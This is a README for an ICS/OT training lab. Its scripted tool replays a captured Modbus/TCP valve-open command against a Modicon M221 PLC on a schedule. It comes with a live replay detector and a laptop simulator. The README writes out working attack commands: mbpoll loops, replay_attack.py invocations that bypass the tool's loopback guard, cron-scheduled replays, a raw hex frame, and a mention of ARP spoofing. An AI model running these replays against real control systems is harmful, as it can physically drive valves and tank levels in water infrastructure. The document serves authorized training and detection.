# Scenario 11 — Modbus/TCP Replay Attack (scripted, scheduled demo)

A small, self-contained demonstration of the **replay attack on water
transmission valves** from the Scenario 11 lab guide. It answers the question
"*can this be done with a script and a little scheduler?*" — **yes**, and this
is a clean, safe, observable way to do it.

Modbus/TCP has **no message authentication and no anti-replay protection**
(no sequence number, nonce or timestamp an endpoint validates). So a recorded,
legitimate *valve-open* write can simply be re-sent over a fresh TCP session and
the PLC obeys it. This demo turns that single write into the "replayed
repeatedly" behaviour the scenario describes, and shows the blue-team side
detecting it.

> ⚠️ **Authorized, isolated ICS/OT training labs only.** Replayed valve commands
> actuate real equipment. The attack tool refuses non-loopback targets unless
> you explicitly pass `--i-am-authorized`. Never point this at production or
> shared OT.

> 📄 **Full instructor/student lab guide:** [`LAB_GUIDE.md`](./LAB_GUIDE.md)
> (also as [`LAB_GUIDE.pdf`](./LAB_GUIDE.pdf)) — Sections 0–13 in the same format
> as the original Scenario 11 guide, adapted to this scripted/scheduler edition.

## Why a script + scheduler (vs. `tcpreplay`)

The lab guide's "one technical gotcha" applies here too: plain `tcpreplay`
**does not work** because the PLC's TCP stack rejects blindly-blasted packets
(wrong sequence numbers / handshake → RST). The reliable method is an
**application-layer replay** — re-issue the decoded command over a *fresh, valid
TCP session*. That is exactly what this script does, once per scheduled tick.

The guide shows the manual version:

```bash
while true; do mbpoll -m tcp -a 1 -0 -t 0 -r 5 192.168.10.50 1; sleep 2; done
```

This project is the maintained, safer equivalent: config-driven target, a real
scheduler (interval / jitter / count / duration), dry-run, a loopback safety
guard, and optional baseline restore.

### Real hardware vs. the simulator

The intended target is your **real hardware** — a physical Modicon M221 PLC and
a physical HMI on an isolated lab VLAN. `replay_attack.py` and
`replay_detector.py` both run directly against that hardware (see
[Real hardware workflow](#real-hardware-workflow-m221--physical-hmi) below).

The bundled `plc_valve_sim.py` / `hmi_client.py` / `run_demo.sh` are **not the
target** — they're a laptop **rehearsal rig** so you can dry-run and understand
the whole tool-chain (and see the detector fire) *before* touching the PLC.

## What's in here

| File | Role | Runs against |
|------|------|--------------|
| `replay_attack.py` | **The scheduled replay tool (red).** Replays a decoded command, a captured hex frame, or a pcap write, on an interval. | real PLC **or** simulator |
| `replay_detector.py` | **Blue-team detector.** Live tshark capture (`--iface`), a pcap (`--pcap`), or the simulator log (`--log`); alerts on replay fingerprints. | real hardware **or** simulator |
| `modbus_tcp.py` | Shared, dependency-free Modbus/TCP frame build/parse. | — |
| `plc_valve_sim.py` | *Rehearsal only.* Simulated M221-style PLC (valve coil, tank register, fill/drain physics, alarms) so you can dry-run without the PLC. | laptop |
| `hmi_client.py` | *Rehearsal only.* Stand-in operator station: polls state, issues legit valve commands. | laptop |
| `run_demo.sh` | *Rehearsal only.* One-command loopback demo of the whole chain. | laptop |

No external packages required (Python 3.8+ stdlib). For **live detection on real
hardware** you need `tshark` (Wireshark) installed and capture privileges;
`scapy` is optional, only for the attack tool's `--pcap` input.

## Real hardware workflow (M221 + physical HMI)

On the isolated lab VLAN (example addressing from the guide: attacker Kali
`192.168.10.100`, HMI `192.168.10.20`, M221 PLC `192.168.10.50`):

**1. Gain visibility & capture the legitimate valve-open** (SPAN/mirror port or
ARP-spoof MITM — as the instructor directs), while the HMI issues a real
valve-open:

```bash
sudo tshark -i eth0 -f "tcp port 502" -w valve_capture.pcap
```

**2. Decode the write in Wireshark.** Filter `modbus.func_code == 5` (write
single coil) and record the **unit id, function code, reference address and
value**. ⚠️ On the M221, `%M5` does **not** necessarily map to Modbus coil
address 5 — use the address you actually see on the wire, not the `%M` number.

**3. Replay it on a schedule against the real PLC** (note `--i-am-authorized`
and `--restore`):

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --func coil --address <ADDR_FROM_CAPTURE> --value on \
        --interval 2 --duration 30 --restore --i-am-authorized
```

Or replay the captured bytes directly instead of retyping the decode:

```bash
python3 replay_attack.py --target 192.168.10.50 --port 502 \
        --pcap valve_capture.pcap --interval 2 --count 15 --i-am-authorized
```

**4. Detect it live from the wire** (separate host/session on the mirror port):

```bash
sudo python3 replay_detector.py --iface eth0 \
        --hmi-ip 192.168.10.20 --plc-ip 192.168.10.50 --valve-coil <ADDR>
```

With attacker ≠ HMI on real hardware, **R2 fires** (valve write from a non-HMI
source) in addition to R1 (repeated identical writes) and R3 (source-port
churn). You can also analyze a capture after the fact with
`replay_detector.py --pcap valve_capture.pcap ...`.

**5. Observe & restore.** Watch the HMI mimic: valve oscillates, tank level
fluctuates, high/low alarms. On cleanup command the valve back to baseline
(`--restore`, or `mbpoll ... 0`) and stop any ARP spoofing.

## Rehearsal on a laptop — the whole scenario in one command

```bash
cd scenario-11-modbus-replay
./run_demo.sh
```

You'll see: the PLC start → the detector start → **one legitimate valve-open**
(the traffic an attacker captures) → a **scheduled replay burst** → the tank
level climbing to a **HIGH ALARM** while `[ALERT R1]` / `[ALERT R3]` fire.

Tune it: `REPLAYS=12 INTERVAL=1 ./run_demo.sh`.

## Rehearsal — run the pieces manually (4 terminals)

Same tools, pointed at the bundled simulator instead of the PLC:

```bash
# 1) simulated PLC (stands in for the M221)
python3 plc_valve_sim.py --port 5020

# 2) blue-team detector (log mode reads the simulator's write log)
python3 replay_detector.py --log plc_writes.log --hmi-ip 127.0.0.1 --valve-coil 5

# 3) legit operator baseline + the capture target
python3 hmi_client.py --port 5020 --poll 2          # live polling
python3 hmi_client.py --port 5020 --open            # one legit valve-open

# 4) the scheduled replay (maps to the guide's decoded FC05, coil 5, value ON)
python3 replay_attack.py --target 127.0.0.1 --port 5020 \
        --func coil --address 5 --value on \
        --interval 2 --count 10 --restore
```

## The replay tool — three ways to supply the captured command

Mirrors the guide's Phase 2 ("identify & isolate the valve-open command"):

```bash
# a) decoded values straight from Wireshark (FC / address / value)
python3 replay_attack.py --func coil --address 5 --value on

# b) the captured Modbus frame as hex (PDU replayed byte-for-byte,
#    only the MBAP transaction id is re-stamped per session)
python3 replay_attack.py --frame 00000000000601050005ff00

# c) a real capture — extract the first Modbus write from a pcap (needs scapy)
python3 replay_attack.py --pcap valve_flow.pcap
```

Scheduler flags: `--interval`, `--jitter`, `--count`, `--duration`, `--once`.
Safety/util flags: `--dry-run`, `--restore`, `--i-am-authorized`, `--timeout`.

## The blue-team detector (guide Section 10, made runnable)

`replay_detector.py` implements the guide's detection ideas as live rules. It
has three ingest sources — pick one:

| Flag | Source | Use |
|------|--------|-----|
| `--iface eth0` | **live tshark capture** | real hardware (needs tshark + capture privileges) |
| `--pcap FILE` | a capture file (`tshark -r`) | offline analysis after the fact |
| `--log FILE` | simulator JSONL write log | laptop rehearsal only |

Live/pcap modes pull the raw `tcp.payload` from tshark and decode the Modbus PDU
with the shared parser, so they don't depend on Wireshark's per-version Modbus
field names. The rules:

- **R1 — repeated identical writes.** Same `(source, func, address, value)`
  ≥ `--count` times within `--window` seconds. This is the Suricata rule from
  the guide (`function 5; threshold count 3, seconds 10`).
- **R2 — non-HMI writer.** A valve-coil write from a source IP that is not the
  known HMI (`--hmi-ip`). *On real hardware the attacker ≠ HMI, so this fires;
  in the loopback rehearsal both are `127.0.0.1`, so R2 stays quiet by design.*
- **R3 — source-port churn.** Many fresh source ports to the PLC in the window —
  the signature of a looped `mbpoll` / `tcpliveplay` opening new sessions.

On real hardware you feed these detections live from the wire (`--iface`); Zeek
+ ICSNPP-Modbus and the Suricata rule in the guide are production-grade
equivalents you can run alongside.

## Mapping to the lab guide phases

| Guide phase | Real hardware | Rehearsal |
|-------------|---------------|-----------|
| Phase 1 — capture legit write | `tshark -i eth0 -f "tcp port 502" -w cap.pcap` | `hmi_client.py --open` |
| Phase 2 — decode FC/addr/value | Wireshark `modbus.func_code == 5` → `--pcap` / `--address` | same |
| Phase 3 — replay repeatedly | `replay_attack.py --target <PLC> --port 502 --i-am-authorized` | `--target 127.0.0.1 --port 5020` |
| Phase 4 — observe impact | HMI mimic: valve oscillation + tank alarms | `plc_valve_sim.py` tank + alarms |
| Section 9 — cleanup/restore | `--restore` (or `mbpoll ... 0`) | `--restore` |
| Section 10 — detection | `replay_detector.py --iface eth0` (R1/R2/R3) | `replay_detector.py --log` |

## Alternative schedulers

The tool has its own scheduler (recommended — controllable, with clean Ctrl+C
and `--restore`). If you specifically want an OS scheduler for the exercise:

```bash
# cron: replay once a minute (single-shot each fire)
* * * * * cd /path/to/scenario-11-modbus-replay && \
  python3 replay_attack.py --once --func coil --address 5 --value on \
  --target 192.168.10.50 --port 502 --i-am-authorized

# systemd timer: a --once ExecStart on an OnUnitActiveSec=2s timer
# watch -n2: watch -n2 'python3 replay_attack.py --once ...'
```

## Safety checklist (from the guide)

- Isolated lab VLAN and the lab PLC only — never production/shared OT.
- Record a baseline valve/tank state before starting; restore in cleanup.
- Confirm repeatedly cycling the valve won't damage the bench/rig.
- The tool refuses non-loopback targets without `--i-am-authorized`.
